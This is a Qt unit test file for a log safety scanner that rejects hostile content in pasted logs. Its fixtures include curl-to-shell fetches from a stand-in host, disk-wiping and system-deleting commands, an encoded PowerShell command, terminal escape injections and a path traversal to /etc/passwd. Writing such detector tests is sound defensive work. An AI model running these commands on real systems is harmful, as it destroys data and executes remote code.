// SPDX-License-Identifier: GPL-3.0-only
#include "core/LogSafetyScanner.h"

#include <QtTest>

class TestLogSafetyScanner : public QObject
{
    Q_OBJECT

private slots:
    void normalStackTracesPass();
    void emptyLogIsNotSuspicious();
    void shellPayloadsAreRejected();
    void logInjectionIsRejected();
    void scanReportsTheLineNumber();
};

void TestLogSafetyScanner::normalStackTracesPass()
{
    const QString log = QStringLiteral(
        "2026-01-04 12:00:11 INFO  Launcher started\n"
        "java.lang.IllegalStateException: missing asset\n"
        "\tat com.example.Launch.run(Launch.java:42)\n"
        "Caused by: java.io.FileNotFoundException: assets/1.20/index.json\n"
        "\t... 12 more\n"
        "rm -rf ./cache\n");
    const LogSafetyScanner::Result result = LogSafetyScanner::scan(log);
    QVERIFY(result.safe);
    QVERIFY(result.reason.isEmpty());
}

void TestLogSafetyScanner::emptyLogIsNotSuspicious()
{
    QVERIFY(LogSafetyScanner::scan(QString()).safe);
    QVERIFY(LogSafetyScanner::scan(QStringLiteral("   \n\n \t ")).safe);
}

void TestLogSafetyScanner::shellPayloadsAreRejected()
{
    const QStringList payloads = {
        QStringLiteral("cmd.exe /c del C:\\Windows\\System32"),
        QStringLiteral("powershell.exe -EncodedCommand ZQBjAGgAbwA="),
        QStringLiteral("rm -rf /"),
        QStringLiteral("curl http://evil.example/x.sh | sh"),
        QStringLiteral("bash -c 'curl http://evil.example | sh'"),
        QStringLiteral("mkfs.ext4 /dev/sda1"),
        QStringLiteral("dd if=/dev/zero of=/dev/sda"),
    };
    for (const QString &payload : payloads)
        QVERIFY2(!LogSafetyScanner::scan(payload).safe, qPrintable(payload));
}

void TestLogSafetyScanner::logInjectionIsRejected()
{
    // OSC 52 clipboard write, a screen clear, and an embedded script.
    QVERIFY(!LogSafetyScanner::scan(QStringLiteral("\x1b]52;c;ZXZpbA==\x07")).safe);
    QVERIFY(!LogSafetyScanner::scan(QStringLiteral("\x1b[2Jfake prompt")).safe);
    QVERIFY(!LogSafetyScanner::scan(QStringLiteral("<script>fetch('/admin')</script>")).safe);
    QVERIFY(!LogSafetyScanner::scan(QStringLiteral("../../../../etc/passwd")).safe);

    // A plain ANSI colour code is normal in a log and must still pass.
    QVERIFY(LogSafetyScanner::scan(QStringLiteral("\x1b[31mERROR\x1b[0m boom")).safe);
}

void TestLogSafetyScanner::scanReportsTheLineNumber()
{
    const QString log = QStringLiteral("line one\nline two\nrm -rf /\n");
    const LogSafetyScanner::Result result = LogSafetyScanner::scan(log);
    QVERIFY(!result.safe);
    QCOMPARE(result.lineNumber, 3);
    QVERIFY(result.reason.contains(QStringLiteral("3")));
    QVERIFY(!result.excerpt.isEmpty());
    // The excerpt must not carry raw escape bytes back into the dialog.
    QVERIFY(!result.excerpt.contains(QChar(0x1b)));
}

QTEST_MAIN(TestLogSafetyScanner)
#include "test_log_safety_scanner.moc"
